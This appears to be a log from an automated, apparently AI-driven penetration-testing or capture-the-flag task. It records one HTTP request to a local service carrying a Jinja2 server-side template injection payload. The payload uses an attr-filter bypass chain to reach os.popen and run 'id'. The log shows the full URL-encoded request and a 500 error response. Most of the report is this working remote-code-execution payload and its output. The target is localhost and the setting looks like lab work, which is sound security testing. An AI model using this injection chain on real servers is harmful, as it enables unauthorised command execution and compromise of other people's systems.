# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: ssti_attr_bypass_chain
- **Call ID**: 3Iwv9BHItS5zCauprgFpoZ7qhwd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: uid=
method: GET
query-params: username={{config|attr('__class__')|attr('__init__')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32828/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32828/)
[info] request packet (394 bytes):
GET /?username=%7B%7Bconfig%7Cattr%28%27__class__%27%29%7Cattr%28%27__init__%27%29%7Cattr%28%27__globals__%27%29%7Cattr%28%27__getitem__%27%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27id%27%29%7Cattr%28%27read%27%29%28%29%7D%7D HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32828 is open
[info] dns: 199ns, connect: 235.119µs, server: 11.904002ms, total: 12.397428ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:394] saved to /home/djx/yakit-projects/temp/http-request-677133044.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-945775841.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Fri, 04 Dec 2026 09:51:30 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
[info] searching keyword pattern: uid=
``````````

## STDERR

(empty)
